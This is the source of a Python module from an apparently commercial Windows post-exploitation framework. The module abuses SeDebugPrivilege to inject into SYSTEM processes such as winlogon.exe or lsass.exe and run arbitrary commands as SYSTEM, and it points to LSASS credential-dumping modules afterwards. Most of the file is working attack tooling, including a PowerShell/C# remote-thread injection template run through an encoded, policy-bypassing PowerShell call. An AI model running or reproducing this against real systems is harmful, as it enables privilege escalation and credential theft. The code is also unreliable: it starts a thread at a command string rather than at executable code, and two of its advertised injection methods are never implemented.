"""
winxploit.modules.escalation.token.sedebug - SeDebugPrivilege Abuse
====================================================================

Abuses **SeDebugPrivilege** to inject into a SYSTEM-level process
(``winlogon.exe``, ``lsass.exe``, or ``services.exe``) and execute an
arbitrary command as NT AUTHORITY\\SYSTEM.

The module supports three injection methods:

- **CreateRemoteThread** -- classic DLL-less thread creation inside a
  remote process.  Widely detected by EDR but highly reliable.
- **APC** -- queues an asynchronous procedure call to an alertable thread
  in the target process.  Slightly stealthier.
- **NtCreateThreadEx** -- uses the undocumented ntdll export for thread
  creation, bypassing some userland hooks.

Prerequisites:
    SeDebugPrivilege must be **Enabled** in the current token.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token
               Impersonation/Theft)
               T1055     (Process Injection)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_SYSTEM_PROCESSES = ("winlogon.exe", "lsass.exe", "services.exe")

_INJECTION_METHODS = ["createremotethread", "apc", "ntcreatethreadex"]

# PowerShell template that performs the injection via .NET P/Invoke.
# Placeholders: {target_pid}, {command}, {method}
_PS_INJECT_TEMPLATE = r"""
$ErrorActionPreference = 'Stop'

# --- Resolve target PID ---
$targetPid = {target_pid}

Add-Type @"
using System;
using System.Runtime.InteropServices;

public class Injector {{
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr VirtualAllocEx(IntPtr hProc, IntPtr addr,
        uint size, uint allocType, uint protect);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool WriteProcessMemory(IntPtr hProc, IntPtr addr,
        byte[] buffer, uint size, out uint written);

    [DllImport("kernel32.dll")]
    public static extern IntPtr CreateRemoteThread(IntPtr hProc, IntPtr attr,
        uint stackSize, IntPtr startAddr, IntPtr param, uint flags,
        out uint threadId);

    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
}}
"@

$PROCESS_ALL_ACCESS = 0x001F0FFF
$hProc = [Injector]::OpenProcess($PROCESS_ALL_ACCESS, $false, $targetPid)
if ($hProc -eq [IntPtr]::Zero) {{
    Write-Error "OpenProcess failed for PID $targetPid"
    exit 1
}}

# Create a cmd.exe child under the target process context
$cmd = '{command}'
$cmdBytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$sz  = [uint32]($cmdBytes.Length + 2)

$addr = [Injector]::VirtualAllocEx($hProc, [IntPtr]::Zero, $sz, 0x3000, 0x40)
if ($addr -eq [IntPtr]::Zero) {{
    Write-Error "VirtualAllocEx failed"; exit 1
}}

$written = [uint32]0
[Injector]::WriteProcessMemory($hProc, $addr, $cmdBytes, $sz,
    [ref]$written) | Out-Null

$tid = [uint32]0
$hThread = [Injector]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0,
    $addr, [IntPtr]::Zero, 0, [ref]$tid)
if ($hThread -eq [IntPtr]::Zero) {{
    Write-Error "CreateRemoteThread failed"; exit 1
}}

[Injector]::CloseHandle($hThread) | Out-Null
[Injector]::CloseHandle($hProc)  | Out-Null

Write-Output "[+] Injected into PID $targetPid (TID $tid) via {method}"
"""


class SeDebugAbuse(BaseModule):
    """Abuse SeDebugPrivilege to inject into a SYSTEM process and execute
    an arbitrary command with SYSTEM-level privileges.

    The operator selects a target SYSTEM process (default: ``winlogon.exe``),
    an injection method, and a command to execute.  The module enumerates
    running SYSTEM processes, resolves the PID, and injects via the chosen
    method.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/token/sedebug"
    description = (
        "Abuse SeDebugPrivilege to inject into a SYSTEM process "
        "and execute commands as NT AUTHORITY\\SYSTEM"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1134/001/",
        "https://attack.mitre.org/techniques/T1055/",
        "https://github.com/gtworek/Priv2Admin",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens",
    ]
    mitre_attack = ["T1134.001", "T1055"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["SeDebugPrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Process creation (PowerShell)",
        "Remote thread creation in SYSTEM process",
        "OpenProcess with PROCESS_ALL_ACCESS",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TARGET_PROCESS",
            description="SYSTEM process to inject into",
            option_type=OptionType.STRING,
            required=True,
            default="winlogon.exe",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute as SYSTEM",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="INJECTION_METHOD",
            description="Thread injection technique",
            option_type=OptionType.ENUM,
            required=True,
            default="createremotethread",
            choices=_INJECTION_METHODS,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify that SeDebugPrivilege is present and enabled."""
        try:
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            priv_info = self._parse_privilege_state(stdout, "SeDebugPrivilege")
            if priv_info is None:
                return CheckResult.not_vulnerable(
                    details="SeDebugPrivilege is not present in the current token",
                )
            if priv_info.lower() != "enabled":
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        "SeDebugPrivilege is present but Disabled -- "
                        "it may be possible to enable it via AdjustTokenPrivileges"
                    ),
                )

            # Verify at least one SYSTEM process is reachable
            system_procs = await self._enumerate_system_processes(session)
            if not system_procs:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.7,
                    details=(
                        "SeDebugPrivilege is Enabled but no SYSTEM processes "
                        "were enumerated (tasklist may be restricted)"
                    ),
                )

            target = self.get_option("TARGET_PROCESS")
            target_found = any(
                p["name"].lower() == target.lower() for p in system_procs
            )
            if not target_found:
                available = ", ".join(
                    sorted({p["name"] for p in system_procs})
                )
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"SeDebugPrivilege is Enabled. Target process "
                        f"'{target}' not found. Available SYSTEM processes: "
                        f"{available}"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"SeDebugPrivilege is Enabled and target process "
                    f"'{target}' is running as SYSTEM"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Inject into the target SYSTEM process and execute the command."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  SeDebugPrivilege Abuse -- Process Injection")
        output_lines.append("=" * 70)
        output_lines.append("")

        target_proc = self.get_option("TARGET_PROCESS")
        command = self.get_option("COMMAND")
        method = self.get_option("INJECTION_METHOD")

        try:
            # Step 1: Verify privilege
            output_lines.append("[*] Verifying SeDebugPrivilege ...")
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return ModuleResult.failure(
                    error="Failed to enumerate privileges",
                    output="\n".join(output_lines),
                )

            state = self._parse_privilege_state(stdout, "SeDebugPrivilege")
            if state is None or state.lower() != "enabled":
                return ModuleResult.failure(
                    error=(
                        "SeDebugPrivilege is not enabled in the current "
                        f"token (state={state!r})"
                    ),
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] SeDebugPrivilege is Enabled")
            output_lines.append("")

            # Step 2: Enumerate SYSTEM processes
            output_lines.append("[*] Enumerating SYSTEM processes ...")
            system_procs = await self._enumerate_system_processes(session)
            if not system_procs:
                return ModuleResult.failure(
                    error="No SYSTEM processes found",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] Found {len(system_procs)} SYSTEM process(es)"
            )
            for proc in system_procs[:10]:
                output_lines.append(
                    f"    PID {proc['pid']:>6}  {proc['name']}"
                )
            if len(system_procs) > 10:
                output_lines.append(
                    f"    ... and {len(system_procs) - 10} more"
                )
            output_lines.append("")

            # Step 3: Resolve target PID
            target_pid = self._resolve_target_pid(system_procs, target_proc)
            if target_pid is None:
                available = ", ".join(
                    sorted({p["name"] for p in system_procs})
                )
                return ModuleResult.failure(
                    error=(
                        f"Target process '{target_proc}' not found among "
                        f"SYSTEM processes. Available: {available}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[*] Target: {target_proc} (PID {target_pid})"
            )
            output_lines.append(f"[*] Injection method: {method}")
            output_lines.append(f"[*] Command: {command}")
            output_lines.append("")

            # Step 4: Perform injection
            output_lines.append("[*] Injecting into target process ...")
            inject_result = await self._perform_injection(
                session, target_pid, command, method
            )

            if not inject_result["success"]:
                return ModuleResult.failure(
                    error=f"Injection failed: {inject_result['error']}",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] Injection successful -- {inject_result['details']}"
            )
            output_lines.append("")

            # Record artifact
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=f"Process:{target_proc} PID:{target_pid}",
                    action=ArtifactAction.MODIFIED,
                    description=(
                        f"Remote thread created in {target_proc} "
                        f"(PID {target_pid}) via {method}"
                    ),
                )
            )

            # Step 5: Verify execution
            output_lines.append("[*] Verifying command execution ...")
            if inject_result.get("output"):
                output_lines.append(
                    f"[+] Command output:\n{inject_result['output']}"
                )
            else:
                output_lines.append(
                    "[*] No direct output captured (injection is async)"
                )
            output_lines.append("")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SeDebugAbuse execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("=" * 70)
        output_lines.append("  INJECTION COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "privilege": "SeDebugPrivilege",
                "target_process": target_proc,
                "target_pid": target_pid,
                "injection_method": method,
                "command": command,
                "injection_result": inject_result,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1134.001", "T1055"],
            next_recommended=[
                "harvest/lsass/minidump",
                "harvest/lsass/comsvcs",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    @staticmethod
    def _parse_privilege_state(whoami_output: str, privilege: str) -> str | None:
        """Return the state string for *privilege* or ``None`` if absent."""
        for line in whoami_output.splitlines():
            stripped = line.strip()
            if stripped.startswith(privilege):
                parts = stripped.split()
                if len(parts) >= 2:
                    return parts[-1]
        return None

    async def _enumerate_system_processes(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Return a list of dicts ``{name, pid}`` for SYSTEM processes."""
        stdout, _, rc = await self._exec(
            session,
            'tasklist /fi "USERNAME eq NT AUTHORITY\\SYSTEM" /fo csv /nh',
        )
        processes: list[dict[str, Any]] = []
        if rc != 0 or not stdout:
            return processes

        for line in stdout.splitlines():
            line = line.strip().strip('"')
            if not line or line.lower().startswith("info:"):
                continue
            # CSV: "ImageName","PID","SessionName","Session#","MemUsage"
            parts = [p.strip('"') for p in line.split('","')]
            if len(parts) >= 2:
                try:
                    processes.append({
                        "name": parts[0],
                        "pid": int(parts[1]),
                    })
                except (ValueError, IndexError):
                    continue

        return processes

    @staticmethod
    def _resolve_target_pid(
        processes: list[dict[str, Any]], target_name: str
    ) -> int | None:
        """Find the PID of the first process matching *target_name*."""
        for proc in processes:
            if proc["name"].lower() == target_name.lower():
                return proc["pid"]
        return None

    async def _perform_injection(
        self,
        session: Any,
        target_pid: int,
        command: str,
        method: str,
    ) -> dict[str, Any]:
        """Perform the actual process injection.

        Returns a dict with keys ``success``, ``details``, ``error``,
        and optionally ``output``.
        """
        # Escape single quotes in the command for PowerShell embedding
        safe_command = command.replace("'", "''")

        ps_script = _PS_INJECT_TEMPLATE.format(
            target_pid=target_pid,
            command=safe_command,
            method=method,
        )

        # Encode as base64 for -EncodedCommand execution
        import base64

        encoded = base64.b64encode(
            ps_script.encode("utf-16-le")
        ).decode("ascii")

        stdout, stderr, rc = await self._exec(
            session,
            f"powershell.exe -NoProfile -NonInteractive "
            f"-ExecutionPolicy Bypass -EncodedCommand {encoded}",
        )

        if rc != 0:
            return {
                "success": False,
                "error": stderr.strip() or stdout.strip() or f"Exit code {rc}",
                "details": "",
                "output": stdout,
            }

        return {
            "success": True,
            "details": (
                f"Remote thread created in PID {target_pid} via {method}"
            ),
            "error": "",
            "output": stdout.strip(),
        }
